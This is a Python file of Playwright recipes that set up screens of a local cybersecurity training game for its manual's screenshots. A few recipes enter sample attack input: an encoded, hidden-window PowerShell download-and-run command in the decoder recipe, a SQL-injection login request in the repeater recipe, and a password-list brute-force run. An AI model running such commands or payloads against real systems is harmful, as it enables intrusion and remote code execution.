"""Screens for the manual's pictures. Each recipe takes a Playwright page and leaves it showing one screen.
Some recipes fake the AI so the pictures show the mentor as it looks with Ollama running."""
import json

BASE = "http://127.0.0.1:8766"
RECIPES = {}


def recipe(name):
    def deco(fn):
        RECIPES[name] = fn
        return fn
    return deco


def _json(route, obj):
    route.fulfill(status=200, content_type="application/json", body=json.dumps(obj))


FAKE_LOCAL = {"installed": {"runtime": True, "models": {"light": False, "standard": True}}, "ready": True, "size": "standard", "suggested": "standard",
              "ram_gb": 31.9, "folder": "apps\\mentor", "download": {"state": "idle", "what": "", "got": 0, "total": 0, "msg": ""},
              "server": {"state": "ready", "msg": "", "build": "vulkan", "model": "Qwen3-4B-Instruct-2507-Q4_K_M.gguf"},
              "sizes": {"light": {"label": "Light - Qwen3 1.7B", "gb": 1.1, "ram_gb": 4, "about": "For PCs with 4-8 GB of memory or an older processor. Quick, good at explaining terms and steps, weaker on long tricky questions."},
                        "standard": {"label": "Standard - Qwen3 4B", "gb": 2.5, "ram_gb": 8, "about": "For PCs with 8 GB+ of memory. Noticeably smarter: better conversation, follow-up questions, logs and scripts. Recommended."}}}


def fake_ai(page, history=None):
    page.route("**/api/ai/status", lambda r: _json(r, {"running": True, "installed": True, "version": "0.13.0", "model": "qwen3:8b", "think": False,
                                                       "models": [{"name": "qwen3:8b", "size_gb": 5.2}, {"name": "qwen3:4b", "size_gb": 2.5}], "loaded": [],
                                                       "mentor": {"backend": "builtin", "ready": True, "starting": False, "label": "Standard - Qwen3 4B (built in)", "msg": ""},
                                                       "backend_choice": "builtin", "local": FAKE_LOCAL}))
    page.route("**/api/ai/history", lambda r: _json(r, {"history": history or []}))


def shell(page, init=None):
    if init:
        page.add_init_script(init)
    page.goto(BASE + "/")
    page.wait_for_selector("#modetabs .mtab")
    page.wait_for_timeout(400)


def to_mode(page, mode):
    page.click(f"#modetabs .mtab[data-m={mode}]")
    page.wait_for_timeout(1200)


# ------------------------------------------------------------------------------------------------ getting started
@recipe("shell-home")
def _home(page):
    shell(page)
    page.click("#brand")
    page.wait_for_selector(".home-grid .home-card")


@recipe("shell-stats")
def _stats(page):
    shell(page)
    page.click("#tb-stats")
    page.wait_for_selector(".st-mode")
    page.wait_for_timeout(300)


@recipe("shell-settings")
def _settings(page):
    fake_ai(page)
    shell(page)
    page.click("#tb-settings")
    page.wait_for_selector(".mt-who")


@recipe("starting")
def _starting(page):
    page.route("**/api/boot", lambda r: _json(r, {"state": "starting", "msg": "Starting the AI mentor (Ollama)..."}))
    page.goto(BASE + "/starting")
    page.wait_for_timeout(2500)


@recipe("starting-missing")
def _starting_missing(page):
    page.route("**/api/boot", lambda r: _json(r, {"state": "missing", "msg": "Ollama isn't installed on this PC."}))
    page.goto(BASE + "/starting")
    page.wait_for_timeout(1200)


@recipe("ollama-setup")
def _ollama(page):
    page.goto(BASE + "/static/ollama-setup.html")
    page.wait_for_timeout(800)


SAMPLE_CHAT = [
    {"role": "user", "content": "What's the difference between containment and eradication?"},
    {"role": "assistant", "content": "**Containment** stops the damage from spreading - isolating a host, disabling an account, blocking an IP.\n\n"
                                     "**Eradication** removes the attacker completely - deleting their persistence, patching the hole they used, "
                                     "rotating credentials.\n\nContain first, so the problem stops growing; eradicate once you know the full scope."},
]


@recipe("mentor")
def _mentor(page):
    fake_ai(page, SAMPLE_CHAT)
    shell(page, "localStorage.setItem('ir.drawer','mentor'); localStorage.setItem('ir.drawerOpen','1');")
    to_mode(page, "ir")
    page.wait_for_selector(".mentor .msg.assistant")


@recipe("notes")
def _notes(page):
    page.route("**/api/notes/get", lambda r: _json(r, {"text": "Shift notes\n- 10.0.8.31 sprayed 104 accounts (02:41-02:43)\n- a.morgan logged on by RDP at 02:47\n"
                                                              "- svc_update created 02:52 -> check persistence\n\nTODO: ask Marcus about krbtgt",
                                                      "pages": [{"key": "general", "shelf": "", "title": "general"}, {"key": "exercise-1", "shelf": "", "title": "exercise-1"},
                                                                {"key": "scripts/count-failed-logons", "shelf": "scripts", "title": "Count failed logons per IP"},
                                                                {"key": "processes/contain-a-compromised-account", "shelf": "processes", "title": "Contain a compromised account"},
                                                                {"key": "chats/krbtgt-reset", "shelf": "chats", "title": "Why reset krbtgt twice"}]}))
    page.route("**/api/notes/save", lambda r: _json(r, {"ok": True}))
    shell(page, "localStorage.setItem('ir.drawer','notes'); localStorage.setItem('ir.drawerOpen','1');")
    to_mode(page, "ir")
    page.wait_for_selector(".notes textarea")


@recipe("help-overlay")
def _help(page):
    shell(page)
    page.click("#brand")
    page.wait_for_timeout(300)
    page.click("#tb-help")
    page.wait_for_selector("#manual-ov:not([hidden])")
    page.wait_for_timeout(1800)


# ------------------------------------------------------------------------------------------------ SOC Analyst
def api(page, mode, action, body=None):
    """Call a mode's API from inside the page, exactly as the game's own buttons do."""
    return page.evaluate("([m, a, b]) => import('/static/core.js').then((c) => c.modeApi(m)(a, b))", [mode, action, body or {}])


def soc_page(page, name, arg_js="null", drawer=None, mission=None, free=False):
    init = "localStorage.setItem('soc.drawerOpen','" + ("1" if drawer else "0") + "');"
    if drawer:
        init += f"localStorage.setItem('soc.drawer','{drawer}');"
    shell(page, init)
    try:
        api(page, "soc", "leave")            # start from a clean slate: no leftover mission from an earlier picture
    except Exception:
        pass
    if mission or free:
        if mission:
            api(page, "soc", "story_start", {"id": mission})
        else:
            api(page, "soc", "free_start")
    to_mode(page, "soc")
    page.evaluate(f"import('/static/soc/ctx.js').then((c) => c.nav('{name}', {arg_js}))")
    page.wait_for_timeout(1200)


@recipe("soc-home")
def _soc_home(page):
    shell(page, "localStorage.setItem('soc.drawerOpen','0');")
    api(page, "soc", "leave")
    to_mode(page, "soc")
    page.wait_for_selector(".soc-home .sh-card")


@recipe("soc-mission")
def _soc_mission(page):
    soc_page(page, "incidents", drawer="mission", mission="3-4")
    page.click("#ir-table tr.click")
    page.wait_for_selector(".ad h2")
    page.click(".hintb")
    page.wait_for_timeout(700)


@recipe("soc-incidents")
def _soc_incidents(page):
    soc_page(page, "incidents", mission="7-1")
    page.click("#ir-table tr.click:has-text('PowerShell')")
    page.wait_for_selector(".ad h2")
    page.wait_for_timeout(400)


@recipe("soc-triage")
def _soc_triage(page):
    _soc_incidents(page)
    page.click("#ad-tri")
    page.wait_for_selector(".tri")
    page.check("input[name=disp][value=tp_escalate]")
    page.check("input[name=sev][value=high]")
    page.fill("#tri-note", "WS01 (amoreno): winword.exe started powershell.exe -enc -w hidden. Decoded, it downloads and runs a script "
                           "from an outside domain, and the proxy shows the request succeeded. Malware ran - escalating to IR.")


@recipe("soc-graded")
def _soc_graded(page):
    _soc_triage(page)
    page.add_style_tag(content="#toasts{display:none !important}")
    page.click("#tri-s")
    page.wait_for_selector(".grade")
    page.wait_for_timeout(600)
    page.evaluate("document.querySelector('.grade').scrollIntoView({block:'end'})")


@recipe("soc-search")
def _soc_search(page):
    soc_page(page, "search", mission="3-4")
    page.fill("#sr-q", "index=linux action=failure")
    page.click("#sr-go")
    page.wait_for_selector(".sr-tl rect", state="attached")
    page.click(".ev")
    page.wait_for_timeout(400)


@recipe("soc-search-stats")
def _soc_search_stats(page):
    soc_page(page, "search", mission="3-4")
    page.fill("#sr-q", "index=linux action=failure | stats count by src_ip, user | sort -count")
    page.click("#sr-go")
    page.wait_for_selector(".sr-table")
    page.wait_for_timeout(300)


@recipe("soc-search-field")
def _soc_search_field(page):
    _soc_search(page)
    page.click(".fld[data-f=src_ip]")
    page.wait_for_selector("#fp-stats")


@recipe("soc-overview")
def _soc_overview(page):
    soc_page(page, "overview", mission="7-1")
    page.wait_for_selector(".dash-grid")


@recipe("soc-cases")
def _soc_cases(page):
    soc_page(page, "cases", mission="7-1")
    al = api(page, "soc", "alerts")["alerts"]
    c = api(page, "soc", "case_new", {"title": "Phishing to PowerShell on WS01", "alerts": [a["id"] for a in al[:3]]})
    t0 = al[0]["time"] if "time" in al[0] else None
    for txt in ["Phishing e-mail delivered to amoreno", "amoreno opens invoice.docm - winword.exe starts powershell.exe",
                "PowerShell downloads a second stage from a .top domain"]:
        api(page, "soc", "case_add", {"id": c["id"], "text": txt, "t": t0})
    api(page, "soc", "case_update", {"id": c["id"], "notes": "Scope so far: WS01 only. No other host contacted the domain (searched index=proxy, index=dns)."})
    page.evaluate(f"import('/static/soc/ctx.js').then((c) => c.nav('cases', {{id: '{c['id']}'}}))")
    page.wait_for_selector(".cs-detail h2")


@recipe("soc-intel")
def _soc_intel(page):
    soc_page(page, "intel", mission="7-1")
    best = None
    for a in api(page, "soc", "alerts")["alerts"]:
        for v in (a.get("dest"), a.get("src")):
            if v and best is None and api(page, "soc", "intel", {"ioc": v})["verdict"] == "malicious":
                best = v
    ioc = best or "203.0.113.7"
    page.fill("#ti-q", ioc)
    page.click("#ti-go")
    page.wait_for_selector(".intel")


@recipe("soc-calendar")
def _soc_calendar(page):
    soc_page(page, "calendar", mission="2-2")
    page.wait_for_selector(".page-h")


@recipe("soc-assets")
def _soc_assets(page):
    soc_page(page, "assets")
    page.wait_for_selector("#as-a")


@recipe("soc-detections")
def _soc_detections(page):
    soc_page(page, "detections")
    page.wait_for_selector(".rule")


@recipe("soc-decoder")
def _soc_decoder(page):
    soc_page(page, "decoder")
    page.fill("#dc-in", "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AdQBwAGQAYQB0AGUALQBjAGgAZQBjAGsALgB0AG8AcAAvAGEAJwApAA==")
    page.click("[data-k=ps]")
    page.wait_for_timeout(500)


@recipe("soc-playbooks")
def _soc_playbooks(page):
    soc_page(page, "playbooks")
    page.wait_for_selector(".pb-head")
    page.check("#pb-rb")
    page.wait_for_timeout(500)


@recipe("soc-learn")
def _soc_learn(page):
    soc_page(page, "learn")
    page.wait_for_selector(".lrn-main h1")


@recipe("soc-drawer-free")
def _soc_free(page):
    soc_page(page, "incidents", drawer="mission", free=True)
    page.wait_for_timeout(600)


@recipe("soc-drills")
def _soc_drills(page):
    soc_page(page, "drills")
    page.wait_for_selector(".ir-start")


@recipe("soc-drill-live")
def _soc_drill_live(page):
    soc_page(page, "drills")
    try:
        api(page, "soc", "drill_abandon")
    except Exception:
        pass
    page.wait_for_selector("#ir-go")
    page.click("#ir-go")
    page.wait_for_selector(".ir-svg")
    page.click("[data-act=investigate]")
    page.wait_for_timeout(900)


@recipe("pk-home")
def _pk_home(page):
    soc_page(page, "pk")
    page.wait_for_selector(".pk-home")


@recipe("pk-analyzer")
def _pk_analyzer(page):
    soc_page(page, "pk")
    try:
        api(page, "soc", "pk_leave")
    except Exception:
        pass
    page.wait_for_selector(".mis.open")
    page.click(".mis[data-mid='2-2']") if page.query_selector(".mis.open[data-mid='2-2']") else page.click(".mis.open")
    page.wait_for_selector("#ws-f")
    page.fill("#ws-f", "http.request")
    page.press("#ws-f", "Enter")
    page.wait_for_timeout(700)
    page.click("#ws-scroll .ws-row")
    page.wait_for_timeout(500)


@recipe("th-home")
def _th_home(page):
    soc_page(page, "th")
    page.wait_for_selector(".th-home")


@recipe("th-work")
def _th_work(page):
    soc_page(page, "th")
    page.wait_for_selector(".th-home .mis.open")
    page.click(".th-home .mis.open")
    page.wait_for_timeout(1200)


# ------------------------------------------------------------------------------------------------ Script Lab
WIN_TOOLS = {"python": r"C:\Users\you\AppData\Local\Programs\Python\Python312\python.exe",
             "bash": r"C:\Program Files\Git\bin\bash.exe",
             "powershell": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"}


def _win_tools(obj):
    """The pictures are taken on Linux; show the languages the way a Windows PC with Git installed reports them."""
    if isinstance(obj, dict):
        for k, path in WIN_TOOLS.items():
            v = obj.get(k)
            if isinstance(v, dict) and "ok" in v:
                v.update(ok=True, path=path, why="")
        if isinstance(obj.get("found"), dict):
            obj["found"].update(bash=WIN_TOOLS["bash"], powershell=WIN_TOOLS["powershell"])
        if isinstance(obj.get("kali"), dict) and "key" in obj["kali"]:
            obj["kali"]["key"] = r"C:\Users\you\.ssh\nightshift_kali"
        for v in obj.values():
            _win_tools(v)
    elif isinstance(obj, list):
        for v in obj:
            _win_tools(v)
    return obj


def windows_tools(page):
    def handle(route):
        r = route.fetch()
        try:
            body = _win_tools(r.json())
        except Exception:
            return route.fulfill(response=r)
        route.fulfill(response=r, body=json.dumps(body), content_type="application/json")
    page.route("**/api/script/**", handle)


def script_page(page, name, mission=None, drawer=None, arg_js="null"):
    windows_tools(page)
    init = "localStorage.setItem('lab.drawerOpen','" + ("1" if drawer else "0") + "');"
    if drawer:
        init += f"localStorage.setItem('lab.drawer','{drawer}');"
    shell(page, init)
    try:
        api(page, "script", "leave")
    except Exception:
        pass
    if mission:
        api(page, "script", "story_start", {"id": mission})
    to_mode(page, "script")
    page.evaluate(f"import('/static/script/app.js').then((a) => a.go('{name}', {arg_js}))")
    page.wait_for_timeout(1400)


ATTEMPT = 'count = 0\nwith open("auth.log") as f:\n    for line in f:\n        if "Failed password" in line:\n            count += 1\nprint("failures:", count)\n'


@recipe("gs-tools")
def _gs_tools(page):
    appsec_page(page, "proxy", mission="3-1", tab="repeater")
    page.wait_for_selector(".toolstrip .ts-i")
    page.click(".toolstrip .ts-i")
    page.wait_for_selector(".toolinfo")
    page.wait_for_timeout(500)


@recipe("script-home")
def _script_home(page):
    script_page(page, "home")
    page.wait_for_selector(".lab-home .lh-card")


@recipe("script-work")
def _script_work(page):
    fake_ai(page, [{"role": "user", "content": "What's the next small step?"},
                   {"role": "assistant", "content": "You already open `auth.log` and loop over it. Next, keep only the lines with "
                    "**Failed password**, then pull out the IP address that comes after the word `from`. Print it to check before you count anything."}])
    script_page(page, "work", mission="2-4", drawer="mentor")
    page.wait_for_selector(".CodeMirror")
    page.click("#ed-run")
    page.wait_for_selector(".out-tabs")
    page.wait_for_timeout(400)


@recipe("script-drill")
def _script_practice(page):
    script_page(page, "home")
    api(page, "script", "drill_start", {"id": "1-4", "langs": ["python"]})
    page.evaluate("import('/static/script/app.js').then(async (a) => { await a.sessionChanged(); a.go('work'); })")
    page.wait_for_selector(".drill-steps")
    page.wait_for_selector(".CodeMirror")
    page.wait_for_timeout(600)


@recipe("script-drill-start")
def _script_practice_start(page):
    script_page(page, "home")
    page.wait_for_selector(".lab-home .lh-card")
    page.evaluate("document.querySelector(\"[data-pr='2-2']\").closest('details').open = true")
    page.click("[data-pr='2-2']")
    page.wait_for_selector("#pr-go")
    page.wait_for_timeout(400)


@recipe("script-files")
def _script_files(page):
    script_page(page, "work", mission="2-1")
    page.click(".wp-tabs [data-t=files]")
    page.wait_for_selector(".filev")


@recipe("script-hints")
def _script_hints(page):
    script_page(page, "work", mission="2-1")
    page.click(".wp-tabs [data-t=hints]")
    page.click("#wp-hint")
    page.wait_for_selector(".steps")
    page.wait_for_timeout(500)


@recipe("script-output")
def _script_output(page):
    script_page(page, "work", mission="2-1")
    page.wait_for_selector(".CodeMirror")
    page.evaluate("(c) => import('/static/script/ctx.js').then((m) => m.S.editor.setValue(c))", ATTEMPT)
    page.click("#ed-run")
    page.wait_for_selector(".cmp")
    page.wait_for_timeout(400)


@recipe("script-playground")
def _script_play(page):
    script_page(page, "playground")
    page.wait_for_selector("#pg-ed .CodeMirror")
    page.click("#pg-run")
    page.wait_for_timeout(1500)


@recipe("script-course")
def _script_course(page):
    script_page(page, "course", arg_js="{id: 'loops'}")
    page.wait_for_selector("#ex-ed .CodeMirror")
    page.click("#ex-run")
    page.wait_for_timeout(1500)


@recipe("script-guides")
def _script_guides(page):
    script_page(page, "guides", arg_js="{tid: 'count_failed_ssh', lang: 'python'}")
    page.wait_for_selector(".steps")
    page.click("[data-run='0']")
    page.wait_for_timeout(1500)


@recipe("script-settings")
def _script_settings(page):
    script_page(page, "settings")
    page.wait_for_selector(".settings-lab")


# ------------------------------------------------------------------------------------------------ AppSec
WIN_BROWSER = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
               "Sec-Ch-Ua": '"Microsoft Edge";v="131", "Chromium";v="131", "Not_A Brand";v="24"', "Sec-Ch-Ua-Platform": '"Windows"'}


def appsec_page(page, name, mission=None, drawer=None, sandbox=False, tab=None, arg_js="null"):
    init = "localStorage.setItem('as.drawerOpen','" + ("1" if drawer else "0") + "');"
    if drawer:
        init += f"localStorage.setItem('as.drawer','{drawer}');"
    if tab:
        init += f"localStorage.setItem('as.ptab','{tab}');"
    page.set_extra_http_headers(WIN_BROWSER)          # the portal's history shows what a Windows browser sends
    shell(page, init)
    try:
        api(page, "appsec", "leave")
    except Exception:
        pass
    if mission:
        api(page, "appsec", "story_start", {"id": mission})
    if sandbox:
        api(page, "appsec", "practice_start")
    to_mode(page, "appsec")
    page.add_style_tag(content="#toasts{display:none !important}")
    page.evaluate(f"import('/static/appsec/app.js').then((a) => a.go('{name}', {arg_js}))")
    page.wait_for_timeout(1500)


def portal_req(page, raw):
    return api(page, "appsec", "repeat", {"raw": raw})


@recipe("appsec-home")
def _as_home(page):
    appsec_page(page, "home")
    page.wait_for_selector(".as-home .ah-card")


@recipe("appsec-layout")
def _as_layout(page):
    appsec_page(page, "proxy", mission="3-1", drawer="tasks", tab="browser")
    page.wait_for_selector("#br-frame")
    page.wait_for_timeout(1500)


@recipe("appsec-history")
def _as_history(page):
    appsec_page(page, "proxy", mission="3-1", tab="browser")
    page.wait_for_timeout(1500)
    page.frame_locator("#br-frame").locator("a[href*=login]").first.click()
    page.wait_for_timeout(1200)
    page.click(".px-tabs [data-t=history]")
    page.wait_for_selector("#hist-list tr.click")
    page.click("#hist-list tr.click")
    page.wait_for_selector(".rr")


@recipe("appsec-repeater")
def _as_repeater(page):
    appsec_page(page, "proxy", mission="3-1", tab="repeater")
    page.wait_for_selector("#rp-raw")
    page.select_option("#rp-tpl", "Login (POST)")
    page.fill("#rp-raw", "POST /login HTTP/1.1\nHost: 127.0.0.1:8767\nContent-Type: application/x-www-form-urlencoded\n\nusername=admin%27--&password=x")
    page.click("#rp-send")
    page.wait_for_selector("#rp-out pre.raw")
    page.wait_for_timeout(500)


@recipe("appsec-intruder")
def _as_intruder(page):
    appsec_page(page, "proxy", mission="6-4", tab="intruder")
    page.wait_for_selector("#in-raw")
    page.select_option("#in-list", "passwords (top 40)")
    page.click("#in-go")
    page.wait_for_selector("#in-res table")
    page.click("#in-res th[data-k=status]")
    page.click("#in-res th[data-k=status]")
    page.wait_for_timeout(400)


@recipe("appsec-review")
def _as_review(page):
    appsec_page(page, "tasks", mission="8-1")
    page.wait_for_selector(".code-rev")
    page.wait_for_timeout(400)


@recipe("appsec-labs")
def _as_labs(page):
    appsec_page(page, "labs", arg_js="{vuln: 'sqli'}")
    page.wait_for_selector(".lvl-box")


# ------------------------------------------------------------------------------------------------ Help Desk
def hd_page(page, name, mission=None, drawer=None, sandbox=False, arg_js="null"):
    init = "localStorage.setItem('hd.drawerOpen','" + ("1" if drawer else "0") + "');"
    if drawer:
        init += f"localStorage.setItem('hd.drawer','{drawer}');"
    shell(page, init)
    try:
        api(page, "helpdesk", "leave")
    except Exception:
        pass
    if mission:
        api(page, "helpdesk", "story_start", {"id": mission})
    if sandbox:
        api(page, "helpdesk", "practice_start")
    to_mode(page, "helpdesk")
    page.add_style_tag(content="#toasts{display:none !important}")
    page.evaluate(f"import('/static/helpdesk/app.js').then((a) => a.go('{name}', {arg_js}))")
    page.wait_for_timeout(1400)


def hd_lockout(page, solve=False):
    """Mission 1-2: work the lockout ticket the way the senior tech does, using the game's own buttons."""
    hd_page(page, "tickets", mission="1-2", drawer="mission")
    page.wait_for_selector(".tk-conv")
    for k in ("greet", "details", "when"):
        page.click(f".tk-conv [data-k={k}]")
        page.wait_for_timeout(250)
    page.click(".tk-conv [data-v=employee_id]")
    page.wait_for_timeout(250)
    page.click(".tk-conv [data-v=callback]")
    page.wait_for_timeout(400)
    if not solve:
        return
    t = api(page, "helpdesk", "ticket", {"id": api(page, "helpdesk", "session")["session"]["active"]})
    api(page, "helpdesk", "admin", {"act": "unlock", "args": {"sam": t["caller_sam"]}})
    for k in ("try", "explain"):
        page.click(f".tk-conv [data-k={k}]")
        page.wait_for_timeout(250)


def hd_fill_form(page):
    g = api(page, "helpdesk", "learn_guide", {"id": "locked_out"})
    t = api(page, "helpdesk", "ticket", {"id": api(page, "helpdesk", "session")["session"]["active"]})
    page.select_option(".rf [data-f=category]", g["cat"])
    page.click(f".rf [data-type={g['kind']}]")
    page.select_option(".rf [data-f=impact]", str(g["impact"]))
    page.select_option(".rf [data-f=urgency]", str(g["urgency"]))
    page.check(f".rf input[name=rf-cause][value='{t['causes'].index(g['cause'])}']")
    page.click(".rf [data-act=resolve]")
    page.select_option(".rf [data-f=code]", g["codes"][0])
    page.fill(".rf [data-f=worknotes]", f"Caller {t['caller'].split(' (')[0]} locked out after several mistyped passwords (Caps Lock). Verified identity: employee ID, "
                                          "then callback to the number on file. Account was locked - unlocked in AD. User signed in successfully while on the phone.")
    page.fill(".rf [data-f=close_notes]", "Your account was locked after a few mistyped passwords. I've unlocked it and you're signed back in. Watch the Caps Lock key!")


@recipe("helpdesk-home")
def _hd_home(page):
    hd_page(page, "home")
    page.wait_for_selector(".hd-home .hh-card")


@recipe("helpdesk-tickets")
def _hd_tickets(page):
    hd_lockout(page)


@recipe("helpdesk-form")
def _hd_form(page):
    hd_lockout(page, solve=True)
    hd_fill_form(page)
    page.evaluate("document.querySelector('.rf').scrollIntoView({block:'start'})")
    page.wait_for_timeout(300)


@recipe("helpdesk-review")
def _hd_review(page):
    hd_lockout(page, solve=True)
    hd_fill_form(page)
    page.on("dialog", lambda d: d.accept())
    page.click("#rf-go")
    page.wait_for_selector("#cf-yes")
    page.click("#cf-yes")
    page.wait_for_selector(".rv-head")
    page.wait_for_timeout(500)


@recipe("helpdesk-directory")
def _hd_dir(page):
    hd_page(page, "tickets", mission="1-2")
    t = api(page, "helpdesk", "ticket", {"id": api(page, "helpdesk", "session")["session"]["active"]})
    page.evaluate(f"import('/static/helpdesk/app.js').then((a) => a.go('directory', {{sam: '{t['caller_sam']}'}}))")
    page.wait_for_selector(".ud .kv")
    page.wait_for_timeout(400)


@recipe("helpdesk-m365")
def _hd_m365(page):
    hd_page(page, "tickets", mission="6-1")
    t = api(page, "helpdesk", "ticket", {"id": api(page, "helpdesk", "session")["session"]["active"]})
    page.evaluate(f"import('/static/helpdesk/app.js').then((a) => a.go('m365', {{sam: '{t['caller_sam']}'}}))")
    page.wait_for_selector(".scroll-s")
    page.wait_for_timeout(400)


@recipe("helpdesk-remote")
def _hd_remote(page):
    hd_page(page, "tickets", mission="5-3")
    page.click(".tk-conv [data-k=consent]")
    page.wait_for_timeout(300)
    page.evaluate("import('/static/helpdesk/ctx.js').then((c) => { c.S.rtab = 'cmd'; })")
    page.click("#th-remote")
    page.wait_for_selector("#rs-go")
    page.click("#rs-go")
    page.wait_for_selector(".rs-tabs")
    page.click(".rs-tabs [data-rt=cmd]")
    page.wait_for_selector("#t-in")
    page.fill("#t-in", "ipconfig")
    page.press("#t-in", "Enter")
    page.wait_for_timeout(900)


# ------------------------------------------------------------------------------------------------ Vuln Management
def vm_page(page, name, mission=None, drawer=None, sandbox=False, arg_js="null"):
    init = "localStorage.setItem('vm.drawerOpen','" + ("1" if drawer else "0") + "');"
    if drawer:
        init += f"localStorage.setItem('vm.drawer','{drawer}');"
    shell(page, init)
    try:
        api(page, "vuln", "leave")
    except Exception:
        pass
    if mission:
        api(page, "vuln", "story_start", {"id": mission})
    if sandbox:
        api(page, "vuln", "practice_start")
    to_mode(page, "vuln")
    page.add_style_tag(content="#toasts{display:none !important}")
    page.evaluate(f"import('/static/vuln/app.js').then((a) => a.go('{name}', {arg_js}))")
    page.wait_for_timeout(1400)


@recipe("vuln-home")
def _vm_home(page):
    vm_page(page, "home")
    page.wait_for_selector(".vm-home .vh-card")


@recipe("vuln-tasks")
def _vm_tasks(page):
    vm_page(page, "tasks", mission="4-3", drawer="tasks")
    page.wait_for_selector(".tcard")
    page.click(".tcard [data-hint]")
    page.wait_for_timeout(700)


@recipe("vuln-assets")
def _vm_assets(page):
    vm_page(page, "assets", mission="4-3")
    page.wait_for_selector("#as-t tr.click")
    page.click("#as-t tr.click:has-text('TRACK01')")
    page.wait_for_selector(".ud .kv")


@recipe("vuln-scanner")
def _vm_scanner(page):
    vm_page(page, "scanner", mission="4-3")
    page.wait_for_selector("#sn-go")
    page.fill("#sn-name", "Servers - credentialed")
    page.check("input[name=sn-type][value=credentialed]")
    page.check("[data-g=Servers]")
    page.click("#sn-go")
    page.wait_for_selector("#sh-det h3")
    page.wait_for_timeout(500)


@recipe("vuln-findings")
def _vm_findings(page):
    vm_page(page, "findings", mission="4-3")
    page.wait_for_selector("#ff-t tr.click")
    page.click("#ff-t tr.click")
    page.wait_for_selector(".fd .kv")
    page.wait_for_timeout(400)


@recipe("vuln-remediation")
def _vm_remed(page):
    vm_page(page, "remediation", mission="4-3", arg_js="{asset: 'TML-DC01'}")
    page.wait_for_selector("#cr-acts .opt-row")
    page.fill("#cr-why", "Apply the August 2020 cumulative update on DC01 (Zerologon, KEV, P1). Risk: DC restart - DC02 serves logons meanwhile. Rollback: uninstall KB. Verify: credentialed rescan.")
    page.check("input[name=cr-k][value=emergency]")


@recipe("vuln-reports")
def _vm_reports(page):
    vm_page(page, "reports", mission="4-3")
    page.wait_for_selector(".kpis")


@recipe("vuln-calc")
def _vm_calc(page):
    vm_page(page, "drills", arg_js="{calc: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H'}")
    page.wait_for_selector(".big-score")


# ------------------------------------------------------------------------------------------------ Digital Forensics
def fx_page(page, start=None, drawer="qs"):
    init = f"localStorage.setItem('fx.drawerOpen','{'1' if drawer else '0'}');" + (f"localStorage.setItem('fx.drawer','{drawer}');" if drawer else "")
    shell(page, init)
    try:
        api(page, "forensics", "leave")
    except Exception:
        pass
    if start:
        api(page, "forensics", "start", start)
    to_mode(page, "forensics")
    page.add_style_tag(content="#toasts{display:none !important}")
    page.wait_for_timeout(1200)
    if start and drawer and page.query_selector(f".fx-drawer [data-t={drawer}]"):
        page.click(f".fx-drawer [data-t={drawer}]")      # the game may have opened before the case did, and fallen back to the mentor tab
        page.wait_for_timeout(300)


@recipe("forensics-home")
def _fx_home(page):
    fx_page(page, drawer=None)
    page.wait_for_selector(".fx-home .card")


@recipe("forensics-case")
def _fx_case(page):
    fx_page(page, start={"kind": "story", "id": "2-1"})
    page.wait_for_selector(".ws-tree")
    page.click(".ws-tree [data-n='view:deleted']")
    page.wait_for_selector(".ftab tr.click")
    page.click(".ftab tr.click.del")
    page.wait_for_timeout(500)
    page.click(".vw-tabs [data-v=meta]")
    page.wait_for_timeout(600)


@recipe("forensics-volume")
def _fx_volume(page):
    fx_page(page, start={"kind": "story", "id": "1-2"})
    page.wait_for_selector(".ws-tree")
    page.click(".ws-tree [data-n=volume]")
    page.wait_for_selector("#vf-go")
    page.click("#vf-go")
    page.wait_for_timeout(600)


# ------------------------------------------------------------------------------------------------ Incident Response
@recipe("ir-home")
def _ir_home(page):
    shell(page, "localStorage.setItem('ir.drawerOpen','0');")
    try:
        api(page, "ir", "leave")
    except Exception:
        pass
    to_mode(page, "ir")
    page.wait_for_selector(".ir-home .card")


@recipe("ir-room")
def _ir_room(page):
    shell(page, "localStorage.setItem('ir.drawerOpen','0');")
    try:
        api(page, "ir", "leave")
    except Exception:
        pass
    api(page, "ir", "start", {"kind": "story", "id": "4"})
    api(page, "ir", "seen_day")
    for _ in range(3):                                    # answer a few injects so the feed, metrics and log have something in them
        v = api(page, "ir", "view")
        inj = v.get("inject")
        if not inj or inj["type"] != "decide":
            break
        api(page, "ir", "act", {"choice": 0})
        api(page, "ir", "seen_day")
    to_mode(page, "ir")
    page.add_style_tag(content="#toasts{display:none !important}")
    page.wait_for_selector(".room-feed")
    if page.query_selector("#in-go"):
        page.click("#in-go")
    page.wait_for_timeout(800)


# ------------------------------------------------------------------------------------------------ Python Academy
def ac_page(page, name, arg_js="null", setup=None):
    shell(page, "localStorage.setItem('ac.drawerOpen','0');localStorage.setItem('ac.font','14');localStorage.setItem('ac.navMin','0');localStorage.setItem('ac.readMin','0');")
    try:
        api(page, "academy", "leave")
    except Exception:
        pass
    if setup:
        setup()
    to_mode(page, "academy")
    page.wait_for_selector(".ac-home")
    page.evaluate(f"import('/static/academy/app.js').then((a) => a.go('{name}', {arg_js}))")
    page.wait_for_timeout(1600)


@recipe("academy-home")
def _ac_home(page):
    ac_page(page, "home")
    page.wait_for_selector(".ac-unit")


@recipe("academy-lesson")
def _ac_lesson(page):
    ac_page(page, "lesson", "'6.3'")
    page.wait_for_selector(".ac-exbox .ac-exh")
    page.evaluate("document.querySelector('.ac-ex-run')?.scrollIntoView({block: 'center'})")
    page.click(".ac-ex-run .ex-run")
    page.wait_for_timeout(1200)


@recipe("academy-check")
def _ac_check(page):
    ac_page(page, "lesson", "'6.3'", setup=lambda: api(page, "academy", "reset_code", {"ex": "6.3b"}))
    page.wait_for_selector("#x-ed .CodeMirror")
    page.click('.ac-extabs [data-x="1"]')            # 6.3b - the lesson may open on a later (new) exercise
    page.wait_for_timeout(400)
    page.evaluate("""() => document.querySelector('#x-ed .CodeMirror').CodeMirror.setValue(
        'total = 0\\nfor user in fails:\\n    total += fails[user]\\nprint(total)\\nprint(len(fails))')""")
    page.click("#x-hint")
    page.wait_for_timeout(700)
